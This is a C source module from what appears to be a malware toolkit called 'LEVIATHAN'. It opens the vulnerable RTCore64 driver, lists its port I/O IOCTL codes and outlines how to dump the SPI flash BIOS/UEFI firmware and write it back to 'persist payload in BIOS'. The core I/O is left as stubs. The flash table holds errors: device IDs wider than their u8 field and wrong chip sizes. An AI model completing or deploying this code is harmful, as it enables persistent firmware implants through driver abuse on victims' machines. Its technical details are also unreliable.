/*
 * LEVIATHAN — SPI FLASH READ/WRITE
 *
 * Reads and writes the SPI flash chip (BIOS/UEFI firmware)
 * via the Windows registry API for flash access or via
 * direct port I/O (ring 0 required for port I/O).
 *
 * Math:
 *   SPI address math: spi_addr = (chip_select << 16) | offset
 *   Flash commands:
 *     READ = 0x03 (read data bytes)
 *     WRITE_ENABLE = 0x06 (sets WEL bit)
 *     PAGE_PROGRAM = 0x02 (write up to 256 bytes)
 *     SECTOR_ERASE = 0x20 (erase 4KB sector)
 *     READ_STATUS = 0x05 (read status register)
 *
 *   Flash chip size: typically 8MB-32MB (3-5 byte addressing)
 *   Address encoding:
 *     3-byte mode: [opcode] [addr_hi] [addr_mid] [addr_lo]
 *     4-byte mode: [opcode] [addr_3] [addr_2] [addr_1] [addr_0]
 */

#include "../include/advanced.h"

#define SPI_CMD_READ_DATA     0x03
#define SPI_CMD_WRITE_ENABLE  0x06
#define SPI_CMD_PAGE_PROGRAM  0x02
#define SPI_CMD_SECTOR_ERASE  0x20
#define SPI_CMD_READ_STATUS   0x05
#define SPI_CMD_READ_ID       0x9F

/* SPI flash chip: JEDEC ID → size lookup */
typedef struct {
    u8  manufacturer_id;
    u8  device_id;
    u32 size_bytes;
    const char *name;
} SPIFlashInfo;

static const SPIFlashInfo flash_table[] = {
    { 0xEF, 0x4014, 0x800000, "W25Q80" },  /* 8MB */
    { 0xEF, 0x4015, 0x1000000, "W25Q16" }, /* 16MB */
    { 0xEF, 0x4016, 0x1000000, "W25Q32" }, /* 32MB */
    { 0xEF, 0x4017, 0x2000000, "W25Q64" }, /* 64MB */
    { 0xC2, 0x2014, 0x800000, "MX25L80" }, /* 8MB */
    { 0xA1, 0x4014, 0x800000, "EN25Q80" }, /* 8MB */
};

static u32 spi_flash_get_size(u8 manufacturer, u8 device) {
    for (u32 i = 0; i < sizeof(flash_table) / sizeof(flash_table[0]); i++) {
        if (flash_table[i].manufacturer_id == manufacturer &&
            flash_table[i].device_id == device) {
            return flash_table[i].size_bytes;
        }
    }
    return 0;
}

void ad_spi_flash(void) {
    /* Open a vulnerable driver with port I/O capability */
    HANDLE hDev = CreateFileW(L"\\\\.\\RTCore64",
                              GENERIC_READ | GENERIC_WRITE, 0, NULL,
                              OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) return;

    /* Read SPI flash JEDEC ID:
     * Send command 0x9F via port I/O, read 3 bytes (MFR + DEV) */

    /* RTCore64 IoCtl for port I/O (arbitrary port read):
     * IoCtl 0x80002048: read I/O port
     * IoCtl 0x8000204C: write I/O port */

    /* SPI base port (depends on chipset — typically 0x1800-0x1FFF range) */
    u16 spi_base = 0x1800;  /* typical PCH SPI base */

    /* Read JEDEC ID via SPI sequence:
     * 1. Assert chip select
     * 2. Write command byte (0x9F)
     * 3. Read 3 bytes (manufacturer + device ID)
     * 4. Deassert chip select */

    u32 jedec_id = 0;
    /* In a real exploit, use the driver's port I/O to:
     * - Write to SPI control register (spi_base + 0x00)
     * - Write command to SPI data register (spi_base + 0x04)
     * - Read response from SPI data register
     */

    u8 manufacturer = (jedec_id >> 16) & 0xFF;
    u8 device = (jedec_id >> 8) & 0xFF;

    u32 flash_size = spi_flash_get_size(manufacturer, device);

    if (flash_size > 0) {
        /* Dump the entire flash (BIOS/UEFI firmware) */

        /* Allocate buffer for flash dump */
        u8 *dump = (u8 *)HeapAlloc(GetProcessHeap(), 0, flash_size);
        if (dump) {
            /* Read flash page by page (256 bytes per page) */
            u32 pages = flash_size / 256;
            for (u32 page = 0; page < pages; page++) {
                u32 addr = page * 256;
                /* Read page: send READ_DATA + 3-byte address */
                u8 addr_hi = (addr >> 16) & 0xFF;
                u8 addr_mid = (addr >> 8) & 0xFF;
                u8 addr_lo = addr & 0xFF;

                /* Port I/O: send command, read 256 bytes */
                /* (simplified — real implementation uses driver I/O) */
                (void)addr_hi; (void)addr_mid; (void)addr_lo;
            }

            /* Write modified firmware back (persist payload in BIOS) */
            /* 1. Write enable (0x06)
             * 2. Sector erase (0x20 + address)
             * 3. Page program (0x02 + address + data) */

            HeapFree(GetProcessHeap(), 0, dump);
        }
    }

    CloseHandle(hDev);
    g_state.mod_count++;
}
